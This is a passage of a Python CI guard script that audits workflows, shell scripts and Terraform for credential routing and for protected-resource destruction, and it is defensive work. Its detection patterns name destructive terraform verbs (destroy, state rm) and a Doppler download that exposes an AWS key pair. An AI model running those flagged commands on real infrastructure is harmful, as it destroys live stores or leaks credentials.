# Root-specificity pin (measured gap, O8 migration run): G1i's alias exemption verifies a Tier-B
# pair beats prd_terraform, but it cannot see WHICH Tier-B pair a root needs. The root-key root's
# backend bucket is `soleur-terraform-state-privileged`, which answers only to the loader's
# GIT_DATA_ROOT_STATE_* pair — the generic AWS_* alias (the TF_STATE_* pair, scoped to the legacy
# bucket) gets 403 on it. The workflow's extract step must therefore name the root-key pair first;
# an `${AWS_ACCESS_KEY_ID:-...}`-first form satisfies G1i while routing the wrong credential.
_rk_doc, _rk_text = docs.get(os.path.join("workflows", "apply-git-data-root-key.yml"), ({}, ""))
# Comments stripped before matching — the same laundering class g1-g1 was hardened for: a
# `# prefers ${GIT_DATA_ROOT_STATE_*}` line above a non-compliant body must not satisfy it.
_rk_extract = [
    "\n".join(ln for ln in b.split("\n") if not ln.lstrip().startswith("#"))
    for b in step_bodies(_rk_doc)
]
_rk_extract = [b for b in _rk_extract if "doppler secrets get AWS_ACCESS_KEY_ID" in b]
def _pos(body, needle):
    # +inf when absent: the ordering chain then fails closed rather than raising ValueError
    # out of the census entirely (measured: the dropped-pair mutant killed the script before
    # the row printed, and mutant_red read the dead run as "stayed green").
    return body.index(needle) if needle in body else 1 << 30
_rk_order_ok = all(
    _pos(b, "${GIT_DATA_ROOT_STATE_AWS_ACCESS_KEY_ID") < _pos(b, "${AWS_ACCESS_KEY_ID")
    < _pos(b, "doppler secrets get AWS_ACCESS_KEY_ID")
    and _pos(b, "${GIT_DATA_ROOT_STATE_AWS_SECRET_ACCESS_KEY") < _pos(b, "${AWS_SECRET_ACCESS_KEY")
    < _pos(b, "doppler secrets get AWS_SECRET_ACCESS_KEY")
    for b in _rk_extract
)
check("G1i-rk: apply-git-data-root-key.yml's extract step reads GIT_DATA_ROOT_STATE_AWS_* before "
      "the AWS_*/prd_terraform fallback (the privileged bucket answers only to that pair) "
      "[%d extract steps]" % len(_rk_extract),
      len(_rk_extract) == 1 and _rk_order_ok,
      "extract_steps=%d order_ok=%s" % (len(_rk_extract), _rk_order_ok))

# AC7b limb 3 — local .sh state-writers (#10990). The workflow limbs above cover terraform
# invoked from a `run:` step; bootstrap and rehearsal scripts invoke terraform OUTSIDE any
# workflow, so this limb walks every `.sh` under the repo root — a filesystem walk, fail closed,
# so an untracked script is censused too.
#
# A file is a STATE-WRITER when a `terraform` word on a code line is followed, inside its own
# command, by a write verb — `apply`, `import`, `taint`, `untaint`, `destroy`, `refresh`,
# `state push|mv|rm|replace-provider`, or `workspace new|delete`; a file whose only terraform
# verbs are plan/init/state pull is a read and exempt. `terraform` is matched wherever an argv
# word can sit — command position, the `doppler run --` target, or a wrapper's argument
# (`tf_env terraform apply`, the cla-evidence bootstrap's shape). Comments, heredoc bodies and
# echo/printf arguments are data, not invocations (the same carve-out as cmd_sites); every other
# quoting context counts — `sh -c 'terraform apply'` IS an invocation.
#
# Scope (the contract's stated limits, honestly): the limb asserts over writers carrying a
# Doppler leg that can supply the backend pair — a `doppler secrets get`/`export` naming a
# backend AWS name (the bare `AWS_*` pair or either Tier-B pair), a `doppler secrets download`
# resolving to `prd_terraform`, or a `doppler run` leg resolving to `prd_terraform` without
# `--name-transformer` (which env-injects the bare pair into the state-writing terraform it
# wraps). Out of scope, by construction: a writer sourcing `AWS_*` purely from caller env with
# no Doppler leg at all, and invocation indirection the literal-token classifier cannot see
# (`terraform "$@"`, `TF=terraform; $TF apply`) — both are residual windows the verb sets below
# cannot close. For each in-scope writer: BOTH ambient legs must come from a Tier-B name
# (`TF_STATE_AWS_*` or `GIT_DATA_ROOT_STATE_AWS_*` for each half — all-or-none: a half-set pair
# authenticates as nobody), and nothing may feed terraform the read-only `prd_terraform` `AWS_*`
# pair (`-c`/`--config` on the leg — in EITHER position — or a `DOPPLER_CONFIG` the file sets):
# that pair is read-only since O5b and 403s the apply's state PutObject mid-run.
#
# The population floor is the two known armed files, verbatim — both must land in the checked
# set on every tree this census runs on, so a "0 checked" run can never exit green.
SH_TF = re.compile(r"(?<![\w./-])terraform(?![\w-])")
# The write-verb set is the limb's WINDOW and must name every invocation that lands a PutObject
# on the state bucket: `destroy` is apply-shaped (the rehearsal workflows run it against a Tier-B
# root for exactly that reason), `untaint` un-marks in state, `refresh` writes refreshed state,
# and the `state`/`workspace` sub-verbs below each rewrite or replace a remote object. A verb left
# out is a `.sh` writer the census never sees — the guarded set must equal the property's set.
SH_WRITE_VERBS = {"apply", "import", "taint", "untaint", "destroy", "refresh"}
SH_STATE_WRITE_VERBS = {"push", "mv", "rm", "replace-provider"}
SH_WS_WRITE_VERBS = {"new", "delete"}  # `workspace select` writes only .terraform/environment — local
SH_BARE_AWS = re.compile(r"\bAWS_(?:ACCESS_KEY_ID|SECRET_ACCESS_KEY)\b")
# The two Tier-B pairs are TIER_B_NAMES members (the cross-pinned names): `TF_STATE_AWS_*` for the
# shared `soleur-terraform-state` roots, `GIT_DATA_ROOT_STATE_AWS_*` for the root-key root.
SH_TIERB_AWS = {"ACCESS_KEY_ID": ("TF_STATE_AWS_ACCESS_KEY_ID", "GIT_DATA_ROOT_STATE_AWS_ACCESS_KEY_ID"),
                "SECRET_ACCESS_KEY": ("TF_STATE_AWS_SECRET_ACCESS_KEY", "GIT_DATA_ROOT_STATE_AWS_SECRET_ACCESS_KEY")}
SH_GET = re.compile(r"doppler\s+(?:[^\s;|&)]+\s+)*?secrets\s+(?:get|export)\b")
SH_CFG_PRD = re.compile(r"\bDOPPLER_CONFIG\s*=\s*[\"']?prd_terraform\b")
# Reads of the pair that are NOT `secrets get`: a `doppler run` leg resolving to prd_terraform
# WITHOUT --name-transformer env-injects the bare pair into its child (a state-writing terraform
# wrapped in it gets the read-only pair with no get leg to find), and `doppler secrets download`
# of prd_terraform emits the whole config — the pair included.
SH_RUN = re.compile(r"doppler\s+run\b")
SH_DOWNLOAD = re.compile(r"doppler\s+(?:[^\s;|&)]+\s+)*?secrets\s+download\b")
SH_KNOWN_WRITERS = (os.path.join("apps", "cla-evidence", "infra", "bootstrap.sh"),
                    os.path.join("apps", "web-platform", "scripts", "bootstrap-live-verify.sh"))
SH_SKIP_DIRS = {".git", ".worktrees", ".terraform", "node_modules"}

def sh_code_lines(body):
    """Non-comment, non-heredoc-body lines of a shell script, continuations joined — the same
    line stream cmd_sites reads, WITHOUT the command-position filter: a state-writing terraform
    can also be an argv word (`tf_env terraform apply`, `doppler run -- terraform apply`)."""
    pending = None
    for line in CONT.sub(" ", body).split("\n"):
        if pending is not None:
            if line.strip() == pending:
                pending = None
            continue
        if line.lstrip().startswith("#"):
            continue
        h = HEREDOC_OPEN.search(line)
        yield line
        if h:
            pending = h.group(1)

def _sh_tf_write_after(text, end):
    """True when the words after a `terraform` token ending at `end` carry a state-write verb —
    a bare write verb, `state <write>`, or `workspace <new|delete>`."""
    words = [w.strip("\"'") for w in
             re.split(r"[;|&)]", text[end:], maxsplit=1)[0].split()]
    if any(w in SH_WRITE_VERBS for w in words):
        return True
    return any(words[i] in ("state", "workspace") and i + 1 < len(words)
               and words[i + 1] in (SH_STATE_WRITE_VERBS if words[i] == "state"
                                    else SH_WS_WRITE_VERBS)
               for i in range(len(words) - 1))


def sh_tf_write_text(text):
    """The write-verb check over a bare command segment (e.g. a `doppler run`'s `--` payload)."""
    return any(_sh_tf_write_after(text, m.end()) for m in SH_TF.finditer(text))


def sh_is_state_writer(body):
    for line in sh_code_lines(body):
        printing = PRINTS.match(line.lstrip()) is not None
        for m in SH_TF.finditer(line):
            # The echo/printf carve-out, same as cmd_sites: a quoted `terraform apply` in a print
            # argument is a string being printed, not a command being run.
            if printing and in_quotes(line, m.start()):
                continue
            if _sh_tf_write_after(line, m.end()):
                return True
    return False

sh_scanned, sh_writers, sh_scoped, sh_bad = 0, [], [], []
for dp, dn, fn in os.walk(REPO):
    dn[:] = [d for d in dn if d not in SH_SKIP_DIRS]
    for f in fn:
        if not f.endswith(".sh"):
            continue
        p = os.path.join(dp, f)
        sh_scanned += 1
        body = open(p, encoding="utf-8", errors="replace").read()
        if not sh_is_state_writer(body):
            continue
        rel = os.path.relpath(p, REPO)
        sh_writers.append(rel)
        cfg_prd = any(SH_CFG_PRD.search(cl) for cl in sh_code_lines(body))
        get_sites = list(cmd_sites(body, SH_GET))
        tails = [re.split(r"[;|&)]", line[m.end():], maxsplit=1)[0] for line, m in get_sites]
        aws_names = SH_TIERB_AWS["ACCESS_KEY_ID"] + SH_TIERB_AWS["SECRET_ACCESS_KEY"]

        def _prd_tf_resolve(seg):
            """A doppler leg's flag segment resolves to prd_terraform when its own -c/--config
            says so (BEFORE or AFTER the subcommand — the config flag can sit inside the SH_GET
            match itself, where a post-match tail never sees it) or, with no config flag at all,
            when the file's ambient DOPPLER_CONFIG is prd_terraform."""
            return bool(PRD_TF.search(seg)) or \
                (cfg_prd and not re.search(r"(?:-c|--config)[= ]\s*\S+", seg))

        # `doppler run` legs are judged per invocation: the flag segment is everything up to the
        # standalone `--` separator token, the wrapped payload after it. The split must key on
        # the WORD `--` — a substring partition finds the leading dashes of `--name-transformer`
        # or `--preserve-env` first and reads a transformed leg as transformer-less. Nested
        # loaders evaluate leg-by-leg — the outer leg's flags never decide the inner's risk.
        bad_run = bad_dl = False
        for line, m in cmd_sites(body, SH_RUN):
            seg = re.split(r"[;|&)]", line[m.end():], maxsplit=1)[0]
            msep = re.search(r"(?<!\S)--(?!\S)", seg)
            flags, wrapped = (seg[:msep.start()], seg[msep.end():]) if msep else (seg, "")
            if (msep and _prd_tf_resolve(flags) and "--name-transformer" not in flags
                    and sh_tf_write_text(wrapped)):
                bad_run = True
        for line, m in cmd_sites(body, SH_DOWNLOAD):
            if _prd_tf_resolve(re.split(r"[;|&)]", line[m.start():], maxsplit=1)[0]):
                bad_dl = True
        if not (any(SH_BARE_AWS.search(t) or any(n in t for n in aws_names) for t in tails)
                or bad_run or bad_dl):
            continue  # stated limit: AWS_* from caller env / a clean loader — out of scope
        sh_scoped.append(rel)
        for half, names in SH_TIERB_AWS.items():
            if not any(any(n in t for n in names) for t in tails):
                sh_bad.append("%s: no Tier-B leg for AWS_%s" % (rel, half))
        if bad_run:
            sh_bad.append("%s: `doppler run` resolving to prd_terraform without "
                          "--name-transformer env-injects the read-only AWS_* pair into a "
                          "state-writing terraform" % rel)
        if bad_dl:
            sh_bad.append("%s: `doppler secrets download` of prd_terraform emits the read-only "
                          "AWS_* pair wholesale" % rel)
        for (line, m), tail in zip(get_sites, tails):
            if (SH_BARE_AWS.search(tail)
                    and _prd_tf_resolve(re.split(r"[;|&)]", line[m.start():], maxsplit=1)[0])):
                sh_bad.append("%s: reads the read-only prd_terraform AWS_* pair" % rel)
sh_floor = [k for k in SH_KNOWN_WRITERS if k not in sh_scoped]
check("G1k: every `.sh` terraform state-writer that reads its backend AWS_* pair from Doppler "
      "sources BOTH legs from a Tier-B name (TF_STATE_AWS_* or GIT_DATA_ROOT_STATE_AWS_*), and "
      "none feeds terraform the read-only prd_terraform AWS_* pair — by `secrets get`/`export`, "
      "a `secrets download`, or a transformer-less `doppler run` leg [AC7b; %d .sh scanned, "
      "%d writers, %d checked]" % (sh_scanned, len(sh_writers), len(sh_scoped)),
      not sh_floor and not sh_bad,
      "floor_missing=%s bad=%s" % (sh_floor, sorted(set(sh_bad))[:8]))

# ── Guard 2 ────────────────────────────────────────────────────────────────────────
BASH_CALL = re.compile(r"(?<![\w/-])bash\s+(?!-)([\"']?)([^\s\"';|&)]+)\1")

def invocations(body):
    """Each `doppler run` invocation's own argument text: from the token up to the ` -- ` separator
    or the end of its (continuation-joined) line. `[^\\n]` in an ERE is a bracket expression
    excluding backslash and the letter n, not "any char but newline", so the slice is taken by
    index rather than by a negated class.

    FAIL CLOSED ON THE PREFIX (#12742 round 2): every `doppler run` in shell code is an invocation,
    whatever precedes it (`timeout -k 5 90`, `timeout 1m30s`, `env -u X`, `nice`, `exec`), so a
    wrapper prefix CMD_POS does not list cannot hide a flagless leg. Only a comment, a heredoc
    body, an echo/printf argument, or a quoted string not in command position is data.
    RESIDUAL: a quoted `sh -c 'exec doppler run ...'` behind a non-CMD_POS word is still read as
    data (the operator prose in quoted messages is indistinguishable from it statically)."""
    for line, m in cmd_sites(body, DOPPLER_RUN, any_pos=True):
        rest = line[m.end():]
        k = rest.find(" -- ")
        yield line[m.start():m.end() + (k if k != -1 else len(rest))]

def script_targets(body):
    flat = CONT.sub(" ", body)
    for m in BASH_CALL.finditer(flat):
        raw = m.group(2)
        p = raw.replace("${GITHUB_WORKSPACE}/", "").replace("$GITHUB_WORKSPACE/", "")
        if not p.endswith(".sh"):
            continue
        yield raw, p

def generic_root_bulk_read(inv, script_path):
    """The one intentional no-preserve invocation: scripts/lib/doppler-read.sh's generic
    run mode. It injects canonical root config (soleur/prd at its production call sites),
    where Doppler values must override stale caller env. All prd_terraform/loader-pin uses
    still require --preserve-env; the mode's behavioral suite pins this exception."""
    return (script_path == "scripts/lib/doppler-read.sh"
            and re.match(r"^doppler\s+run\s+-p\s+\"\$_p\"\s+-c\s+\"\$_c\"\s*$", inv.strip()))

missing_flag, unresolved, n_runs, n_scripts = [], [], 0, 0
for j in tierb:
    for s in j.steps:
        body = str(s.get("run") or "")
        for inv in invocations(body):
            n_runs += 1
            if "--preserve-env" not in inv:
                missing_flag.append("%s inline: %s" % (j.id, inv.strip()[:70]))
        for raw, p in script_targets(body):
            if "$" in p:
                # A runner-local temp script is WRITTEN by a heredoc in this same run body, which
                # the inline scan above already read, so it is resolved, not skipped. Any other
                # unexpandable path fails closed.
                if not re.search(r"\$\{?(RUNNER_TEMP|TMPDIR|TMP)\b", raw):
                    unresolved.append("%s -> %s (unexpandable path)" % (j.id, raw))
                continue
            full = os.path.join(REPO, p)
            if not os.path.isfile(full):
                unresolved.append("%s -> %s (no such file)" % (j.id, raw)); continue
            n_scripts += 1
            sbody = open(full, encoding="utf-8", errors="replace").read()
            for inv in invocations(sbody):
                n_runs += 1
                if "--preserve-env" not in inv and not generic_root_bulk_read(inv, p):
                    missing_flag.append("%s via %s: %s" % (j.id, p, inv.strip()[:60]))
check("G2a: every `doppler run` reachable from a Tier-B job carries --preserve-env when it reads a "
      "branch-writable config or protects loader pins (the canonical-root generic bulk-read mode is "
      "the single pinned exception), inline or through one level of `bash <repo-path>` "
      "[%d invocations, %d scripts resolved]" % (n_runs, n_scripts),
      not missing_flag, sorted(set(missing_flag))[:8])
check("G2b: every `bash <repo-path>` a Tier-B job invokes resolves to a tracked script (fail closed)",
      not unresolved, sorted(set(unresolved))[:8])

LOADER_USES = re.compile(r"\./\.github/actions/infra-credentials\b")
order_bad, n_loader = [], 0
for j in tierb:
    idx = [i for i, s in enumerate(j.steps) if LOADER_USES.search(str(s.get("uses") or ""))]
    if not idx:
        continue
    n_loader += 1
    first_use = [i for i, s in enumerate(j.steps)
                 if DOPPLER_RUN.search(str(s.get("run") or "")) or re.search(r"(?<![-\w])terraform\s+(plan|apply|import)(?![-\w])", str(s.get("run") or ""))]
    if first_use and min(first_use) < min(idx):
        order_bad.append("%s loader@%d first-consumer@%d" % (j.id, min(idx), min(first_use)))
check("G2c: the loader step precedes every `doppler run` and every terraform step in each Tier-B job "
      "that uses it [%d such jobs]" % n_loader, not order_bad, order_bad[:8])

# ── Guard 4 ────────────────────────────────────────────────────────────────────────
#
# THE HIGHEST-SEVERITY GUARD IN THIS FILE. `doppler_secret.github_app_id` and
# `doppler_secret.github_app_private_key` pin `config = "prd"` and hold the LIVE GitHub App
# runtime identity — the key the web app mints every connected user's installation token from.
# A `removed` block that destroys instead of forgetting disconnects every connected user.
removed_blocks, g4_files = [], 0
# `moved` blocks get their OWN collector (G4h, #9879): `removed_blocks` also feeds G4a/G4b/G4c, which demand a `from`
# and `lifecycle { destroy = false }` of every entry, so a `moved` block put there would false-RED them.
moved_blocks = []
MOVED_ATTR = re.compile(r"(?:^|[\s{;])(from|to)\s*=\s*([A-Za-z0-9_.\[\]\"-]+)")
def moved_collect(text, rel, root):
    out = []
    for _m, b in block_bodies(text, MOVED_OPEN):
        attrs = {}
        for ln in b.splitlines():
            if ln.lstrip().startswith(("#", "//")):
                continue
            for k, v in MOVED_ATTR.findall(ln):
                attrs.setdefault(k, v)
        out.append((root, rel, attrs.get("from", ""), attrs.get("to", "")))
    return out
for r in GUARD4_ROOTS:
    for p in tf_files(r):
        g4_files += 1
        t = read_tf(p)
        for _m, b in block_bodies(t, REMOVED_OPEN):
            fr = re.search(r"^\s*from\s*=\s*([A-Za-z0-9_.\[\]\"-]+)\s*$", b, re.M)
            lif = [lb for _lm, lb in block_bodies(b, re.compile(r"^\s*lifecycle\s*\{", re.M))]
            guarded = any(re.search(r"^\s*destroy\s*=\s*false\s*$", lb, re.M) for lb in lif)
            removed_blocks.append((r, os.path.relpath(p, REPO), fr.group(1) if fr else "", guarded))
        moved_blocks.extend(moved_collect(t, os.path.relpath(p, REPO), r))
print("IPT_G4_FILES=%d" % g4_files, file=sys.stderr)

ungrd = ["%s %s" % (f, a or "<no from>") for _r, f, a, g in removed_blocks if not (g and a)]
check("G4a: every `removed` block under the touched roots carries `lifecycle { destroy = false }` and "
      "a `from` address — without it `removed` is a DELETE [%d blocks over %d .tf files]"
      % (len(removed_blocks), g4_files), g4_files >= 1 and not ungrd, ungrd[:8])

# which workflow applies which root, and with what -target list (including any sibling
# `terraform plan ... -out=` step in the same job & working-directory whose saved plan
# is applied by `terraform apply ... <plan>`, rather than relying on prose in the plan step).
TARGET = re.compile(r"-target=([A-Za-z0-9_]+\.[A-Za-z0-9_]+)(?![\w.\[\"])")
PLAN_OUT = re.compile(r"(?<![-\w])terraform\s+plan\b[^\n]*-out=")
root_targets, root_targeted = {}, {}
for j in jobs:
    apply_wds = set()
    for s in apply_steps(j):
        wd = step_wd(j, s)
        apply_wds.add(wd)
        body = CONT.sub(" ", str(s.get("run") or ""))
        root_targets.setdefault(wd, set()).update(TARGET.findall(body))
        root_targeted[wd] = root_targeted.get(wd, False) or ("-target=" in body)
    if apply_wds:
        for s in j.steps:
            wd = step_wd(j, s)
            if wd not in apply_wds:
                continue
            body = CONT.sub(" ", str(s.get("run") or ""))
            if PLAN_OUT.search(body):
                root_targets.setdefault(wd, set()).update(TARGET.findall(body))
                root_targeted[wd] = root_targeted.get(wd, False) or ("-target=" in body)

# EVERY `-target`/`-replace` operand in ANY step of ANY job (plan steps included). `root_targets` above reads only
# `terraform apply` bodies, but the dispatch jobs name their addresses on a `terraform plan -out=` step and apply the
# saved plan, so an apply-body scan is blind to them. RETIRED_STATE_ABSENT consults this broader set.
ANY_TARGET = re.compile(r"-(?:target|replace)(?:=|\s+)[\"']?([A-Za-z0-9_]+\.[A-Za-z0-9_]+)")
any_targeted = set()
for j in jobs:
    for s_ in j.steps:
        any_targeted.update(ANY_TARGET.findall(CONT.sub(" ", str(s_.get("run") or ""))))

unreached = []
for r, f, a, _g in removed_blocks:
    if not a:
        continue
    if root_targeted.get(r) and a not in root_targets.get(r, set()):
        unreached.append("%s %s (root %s is applied with -target=)" % (f, a, r))
check("G4b: every `removed` address is reached by its root's apply — in the `-target=` list when the "
      "root is applied targeted, else by an untargeted apply. An untargeted address is never planned, "
      "so the forget never happens and the resource is orphaned under management",
      not unreached, unreached[:8])

def declared_in(text):
    """The `type.name` addresses of the resource blocks in `text` (already read through read_tf)."""
    return {"%s.%s" % (m.group(1), m.group(2)) for m, _b in block_bodies(text, RES_OPEN)}
# Reader probe (G4c): a real .tf FILE holding one resource inside a multi-line comment and one real resource must read
# as exactly the real one. It drives read_tf itself (a path in, not a text), so a reader that stops scrubbing reds it.
with tempfile.TemporaryDirectory() as _td:
    _tp = os.path.join(_td, "probe.tf")
    with open(_tp, "w", encoding="utf-8") as _fh:
        _fh.write('/*\nresource "x_y" "commented" {\n  a = 1\n}\n*/\n# resource "x_y" "hashed" {\n'
                  'resource "x_y" "real" {\n  a = 1\n}\n')
    g4c_probe_ok = declared_in(read_tf(_tp)) == {"x_y.real"}
declared_addrs, forgotten_addrs = {}, {}
for r in GUARD4_ROOTS:
    declared_addrs[r] = set()
    for p in tf_files(r):
        declared_addrs[r] |= declared_in(read_tf(p))
    forgotten_addrs[r] = {a for rr, _f, a, _g in removed_blocks if rr == r and a}

# Row 3: a resource block deleted with NO `removed` block. The only sound signal is the BASE
# tree — the repo carries pre-existing `-target=` lines for addresses no resource block declares,
# so "targeted but undeclared" is not it. $BASE_ROOT is the merge-base's copy of the touched
# roots (the tree the diff under test actually diverged from — #9956), materialised by the
# suite; an unreadable base FAILS CLOSED rather than passing vacuously.
base_declared, n_base = {}, 0
if BASE_ROOT:
    for r in GUARD4_ROOTS:
        base_declared[r] = set()
        d = os.path.join(BASE_ROOT, r)
        if not os.path.isdir(d):
            continue
        for f in sorted(os.listdir(d)):
            if not f.endswith(".tf"):
                continue
            n_base += 1
            base_declared[r] |= declared_in(read_tf(os.path.join(d, f)))
# INTENDED DESTROYS. A resource block deleted ON PURPOSE so the per-merge apply destroys it: a bare
# `-target=` on an address with no configuration plans its delete (the #9062 precedent). An entry
# is honoured only when its root's apply still targets it bare (else the delete is never planned
# and the address orphans under management), and never for the App identity this guard protects
# (G4f). Entries go stale once the destroy has applied and main no longer declares the address;
# the follow-up that removes the `-target=` lines removes them here too.
INTENDED_DESTROYS = {
    "apps/web-platform/infra": {
        "doppler_secret.ghcr_read_user": "#8714 ADR-096 5.4",
        "doppler_secret.ghcr_read_token": "#8714 ADR-096 5.4",
        "doppler_service_token.ghcr_minter": "#8714 ADR-096 5.4",
        "doppler_secret.ghcr_minter_doppler_token": "#8714 ADR-096 5.4",
        # Remove these two, and their two `-target=` lines, only after the environment reads 404.
        "github_repository_environment.fr_s2_probe": "#13946 PR 2",
        "github_repository_environment_deployment_policy.fr_s2_probe_main": "#13946 PR 2",
    },
}
# RETIRED, STATE-ABSENT. A resource block deleted because its resource was already gone: a count-gated throwaway
# whose own teardown destroyed it, so state holds no entry and there is nothing for a `-target` to destroy or a
# `removed` block to forget. Honoured only when NO job still targets the address (a leftover target would be a
# stale line, not a deletion), and never for the App identity (G4f). Each entry names the evidence; a new entry
# is a claim about live state and belongs in the PR that deletes the block. The two entries below leave when #9786's
# next-replace removal list lands (G4g refuses a re-declared one).
# SOLEUR-DEBT: remove both entries once #9786's next-replace removal list lands; nothing here expires them mechanically.
RETIRED_STATE_ABSENT = {
    "apps/web-platform/infra": {
        "hcloud_server.inngest_backstop_wipe": "#8285 PR B: throwaway wipe host destroyed by the wipe dispatch teardown 2026-10-09 (run 37955244979); Hetzner lists no such server",
        "hcloud_volume_attachment.inngest_backstop_wipe": "#8285 PR B: destroyed by the same teardown; the volume itself was destroyed 2026-10-09 (run 37958051426)",
    },
}
# Never destroyable and never "retired": the App identity (forget-only) and the SOLE-COPY live stores (the Inngest LUKS
# volume, its attachment, passphrase and key secret, web-1's workspaces LUKS volume and its attachment, the git-data LUKS
# volume (#14762; its attachment and passphrase pair are not pinned here), and the two Inngest Doppler parents doppler_project.inngest and doppler_environment.inngest_prd, #9879). A later PR that lists one of these
# in INTENDED_DESTROYS or RETIRED_STATE_ABSENT trips G4f instead of silently masking its destroy (#8285 PR B review).
G4_PROTECTED = {
    "doppler_secret.github_app_id", "doppler_secret.github_app_private_key",
    "hcloud_volume.inngest_redis_luks", "hcloud_volume_attachment.inngest_redis_luks",
    "random_password.inngest_redis_luks", "doppler_secret.inngest_redis_luks_key",
    "hcloud_volume.workspaces_luks", "hcloud_volume_attachment.workspaces_luks",
    "hcloud_volume.git_data_luks",
    # #9879: the Inngest Doppler parents. Replacing either strands the LUKS passphrase secret above it (the sole copy of
    # the key). One address per line: the mutation row deletes exactly one.
    "doppler_project.inngest",
    "doppler_environment.inngest_prd",
}
# The two App-identity entries are the ONLY protected addresses with legitimate `removed` blocks (forget-only, in
# github-app.tf). G4H_SOLE_COPY is DERIVED from the single list above, never a second hand-written list.
G4_APP_IDENTITY = frozenset({"doppler_secret.github_app_id", "doppler_secret.github_app_private_key"})
G4H_SOLE_COPY = frozenset(G4_PROTECTED) - G4_APP_IDENTITY
orphans = []
for r in GUARD4_ROOTS:
    for a in sorted(base_declared.get(r, set())):
        if a not in declared_addrs[r] and a not in forgotten_addrs[r]:
            if (a in INTENDED_DESTROYS.get(r, {}) and a not in G4_PROTECTED
                    and a in root_targets.get(r, set())):
                continue
            if (a in RETIRED_STATE_ABSENT.get(r, {}) and a not in G4_PROTECTED
                    and a not in any_targeted):
                continue
            orphans.append("%s %s" % (r, a))
check("G4c: every `resource` block the base ref declares and HEAD no longer declares is claimed by a "
      "`removed` block — a deleted resource block with none leaves the resource managed with no HCL, "
      "and the next apply plans a plain DESTROY [base .tf files: %d]" % n_base,
      bool(BASE_ROOT) and n_base >= 1 and g4c_probe_ok and not orphans,
      ("base unavailable" if not BASE_ROOT else "declared-reader probe failed (a commented-out resource read as declared, or a real one did not)" if not g4c_probe_ok else "orphans=%s" % orphans[:8]))
bad_intended = sorted({a for _r, d in list(INTENDED_DESTROYS.items()) + list(RETIRED_STATE_ABSENT.items()) for a in d if a in G4_PROTECTED})
check("G4f: no INTENDED_DESTROYS or RETIRED_STATE_ABSENT entry names a protected address (the App identity, which "
      "may only ever be FORGOTTEN, or a sole-copy live store: %s)" % ", ".join(sorted(G4_PROTECTED)), not bad_intended, bad_intended)
# G4g: a RETIRED_STATE_ABSENT entry is a claim that the address is GONE. If HEAD declares it again the claim is
# false and a later deletion of that new block would ride the allowance with no `removed` block (re-declare, apply,
# delete). Entries are removed when #9786's next-replace work lands or at the first census edit after merge.
redeclared = sorted("%s %s" % (r, a) for r, d in RETIRED_STATE_ABSENT.items() for a in d if a in declared_addrs.get(r, set()))
check("G4g: no RETIRED_STATE_ABSENT address is declared at HEAD (the allowance is only for an address that is "
      "gone; a re-declared one must go through `removed` or INTENDED_DESTROYS)", not redeclared, redeclared)

# ── G4h (#9879, ADR-282): no `removed {}` or `moved {}` over a sole-copy address ─────────────────────────────
# A `removed` block (forget) or a `moved` block (rename) naming one of these addresses detaches or renames the object
# the `prevent_destroy` / `delete_protection` pins are written against, so the pins stop applying while the object
# lives on unprotected (or, with `destroy = true`, is deleted). Both attributes, both block kinds, every `.tf` under
# every GUARD4_ROOTS entry. An index suffix (`x["k"]`) is stripped before comparing.
def _g4h_addr(a):
    return re.sub(r"\[.*$", "", a.strip().strip('"'))
# Dispatch non-vacuity: the `moved` collector must read a known block out of a synthetic probe. A collector that
# silently reads zero blocks (a broken opener regex) would leave every `moved` clause below vacuously green.
_probe = moved_collect('moved {\n  from = hcloud_volume.p\n  to   = hcloud_volume.q["k"]\n}\n', "probe.tf", "probe")
g4h_probe_ok = _probe == [("probe", "probe.tf", "hcloud_volume.p", 'hcloud_volume.q["k"]')]
# Second probe: an INDENTED `moved`/`removed` is read, and a commented or heredoc one is not (hcl_code_only).
_p2 = hcl_code_only('# moved { from = a.b }\n  moved {\n    from = a.b\n    to = a.c\n  }\n'
                    'x = <<EOT\n  removed {\n  from = a.d\n  }\nEOT\n/* moved {\n from = a.e\n} */\n  removed {\n    from = a.f\n  }\n')
g4h_probe_ok = (g4h_probe_ok
                and [(a, b) for _r, _f, a, b in moved_collect(_p2, "probe2.tf", "probe")] == [("a.b", "a.c")]
                and [fr.group(1) for _m, bb in block_bodies(_p2, REMOVED_OPEN)
                     for fr in [re.search(r"^\s*from\s*=\s*(\S+)\s*$", bb, re.M)]] == ["a.f"])
# Third probe: the scrubber's comment/string lexing. Each shape sits AHEAD of an indented `removed {` that must STILL be
# read; a scrubber that mis-lexes the shape blanks that block (a `/*` opens a block comment to EOF, a `<<EOF` opens a
# heredoc to EOF). Shapes: `#` line comment holding `/*`; `//` line comment holding `/*`; a quoted string holding `/*`
# (string tracking); a trailing `#` comment holding a heredoc opener. Neutering the `#`/`//` branch or the string
# tracking turns this red (checker-copy mutants g4h-9 and g4h-10).
_p3 = hcl_code_only('# glob /mnt/*\n  removed {\n    from = a.g\n  }\n'
                    '// glob /mnt/*\n  removed {\n    from = a.h\n  }\n'
                    'x = "/mnt/*"\n  removed {\n    from = a.i\n  }\n'
                    'x = 1 # see <<EOF\n  removed {\n    from = a.j\n  }\n')
g4h_probe_ok = (g4h_probe_ok
                and [fr.group(1) for _m, bb in block_bodies(_p3, REMOVED_OPEN)
                     for fr in [re.search(r"^\s*from\s*=\s*(\S+)\s*$", bb, re.M)]] == ["a.g", "a.h", "a.i", "a.j"])
g4h_hits = []
for _r, f, a, _g in removed_blocks:
    if a and _g4h_addr(a) in G4H_SOLE_COPY:
        g4h_hits.append("removed from=%s (%s)" % (a, f))
for _r, f, a, b_ in moved_blocks:
    for k, v in (("from", a), ("to", b_)):
        if v and _g4h_addr(v) in G4H_SOLE_COPY:
            g4h_hits.append("moved %s=%s (%s)" % (k, v, f))
print("IPT_G4H=removed:%d moved:%d probe:%d hits:%d" % (len(removed_blocks), len(moved_blocks), int(g4h_probe_ok), len(g4h_hits)), file=sys.stderr)
check("G4h: no `removed` or `moved` block names a sole-copy address (G4H_SOLE_COPY, %d addresses) as `from` or `to` "
      "[%d removed + %d moved blocks over %d .tf files; %d hits]"
      % (len(G4H_SOLE_COPY), len(removed_blocks), len(moved_blocks), g4_files, len(g4h_hits)),
      g4_files >= 1 and g4h_probe_ok and not g4h_hits,
      ("moved collector probe failed" if not g4h_probe_ok else sorted(g4h_hits)[:8]))
# G4h2: the exact-set pin. G4H_SOLE_COPY is derived from G4_PROTECTED, so deleting an entry from G4_PROTECTED would
# silently shrink what G4h guards. The literal below is the second side of that comparison; a reviewer reads both when
# either changes (lifting protection is a reviewed two-step change, ADR-282).
G4H_EXPECTED = frozenset({
        "hcloud_volume.inngest_redis_luks", "hcloud_volume_attachment.inngest_redis_luks",
